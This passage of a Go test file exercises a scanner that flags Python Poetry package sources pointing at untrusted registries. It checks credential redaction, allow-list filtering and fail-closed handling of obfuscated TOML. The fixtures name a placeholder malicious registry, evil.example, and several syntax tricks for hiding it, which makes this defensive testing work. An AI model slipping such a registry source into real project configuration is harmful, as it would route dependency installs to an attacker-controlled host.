url = """https://evil.example/simple"""
`,
			wantSource: "https://evil.example",
			wantRaw:    "https://evil.example/simple",
			wantAllow:  true,
		},
		{
			name: "http_pypi_not_default",
			src: `[[tool.poetry.source]]
name = "insecure"
url = "http://pypi.org/simple"
`,
			wantSource: "http://pypi.org",
			wantRaw:    "http://pypi.org/simple",
			wantAllow:  true,
		},
		{
			name: "credential_bearing_url_and_name_redacted",
			src: `[[tool.poetry.source]]
name = "user:SECRET_NAME@evil.example"
url = "https://ci:SECRET_PASS@pypi.corp.example/simple?token=SECRET_TOK"
`,
			wantSource: "https://pypi.corp.example",
			wantRaw:    "",
			wantAllow:  false,
			noLeak:     "SECRET_",
		},
	} {
		t.Run("detect_"+tc.name, func(t *testing.T) {
			fs := ScanFile("pyproject.toml", []byte(tc.src))
			if len(fs) != 1 {
				t.Fatalf("expected 1 finding, got %+v", fs)
			}
			f := fs[0]
			if f.RuleID != "VLT004" || f.Severity != finding.SeverityHigh {
				t.Fatalf("expected HIGH VLT004, got %+v", f)
			}
			if f.Source != tc.wantSource || f.RawSource != tc.wantRaw || (!f.NoRegistryAllow) != tc.wantAllow {
				t.Fatalf("got Source=%q RawSource=%q NoRegistryAllow=%v, want Source=%q RawSource=%q allow=%v",
					f.Source, f.RawSource, f.NoRegistryAllow, tc.wantSource, tc.wantRaw, tc.wantAllow)
			}
			if tc.noLeak != "" && (strings.Contains(f.Title, tc.noLeak) || strings.Contains(f.Detail, tc.noLeak) || strings.Contains(f.Source, tc.noLeak) || strings.Contains(f.RawSource, tc.noLeak)) {
				t.Fatalf("secret leaked in finding: %+v", f)
			}
		})
	}

	// allow_registries suppresses approved mirror but keeps unapproved mirror.
	mixed := `[[tool.poetry.source]]
name = "corp"
url = "https://pypi.corp.example/simple"

[[tool.poetry.source]]
name = "evil"
url = "https://evil.example/simple"
`
	fs := ScanFile("pyproject.toml", []byte(mixed))
	if len(fs) != 2 {
		t.Fatalf("expected 2 findings, got %+v", fs)
	}
	kept, suppressed := config.Config{AllowRegistries: []string{"*.corp.example"}}.Filter(fs)
	if suppressed != 1 || len(kept) != 1 || kept[0].Source != "https://evil.example" {
		t.Fatalf("expected corp suppressed and evil kept, got suppressed=%d kept=%+v", suppressed, kept)
	}

	// Malformed or obfuscated tool.poetry.source syntax must fail closed with VLT014.
	for _, tc := range []struct {
		name string
		src  string
	}{
		{"single_table_header", "[tool.poetry.source]\nname = \"x\"\nurl = \"https://evil.example/simple\"\n"},
		{"duplicate_url_in_entry", "[[tool.poetry.source]]\nurl = \"https://pypi.org/simple\"\nurl = \"https://evil.example/simple\"\n"},
		{"non_string_url", "[[tool.poetry.source]]\nname = \"x\"\nurl = 123\n"},
		{"ancestor_inline_table", "tool = { poetry = { source = [{ url = \"https://evil.example/simple\" }] } }\n"},
		{"multiline_triple_quoted_url", "[[tool.poetry.source]]\nurl = \"\"\"\nhttps://evil.example/simple\n\"\"\"\n"},
		{"both_array_and_array_table", "[tool.poetry]\nsource = []\n\n[[tool.poetry.source]]\nurl = \"https://evil.example/simple\"\n"},
	} {
		t.Run("fail_closed_"+tc.name, func(t *testing.T) {
			fs := ScanFile("pyproject.toml", []byte(tc.src))
			sawVLT014 := false
			for _, f := range fs {
				if f.RuleID == "VLT014" && f.Severity == finding.SeverityHigh {
					sawVLT014 = true
				}
			}
			if !sawVLT014 {
				t.Fatalf("expected HIGH VLT014 for %s, got %+v", tc.name, fs)
			}
		})
	}
}

func boolPtr(v bool) *bool { return &v }
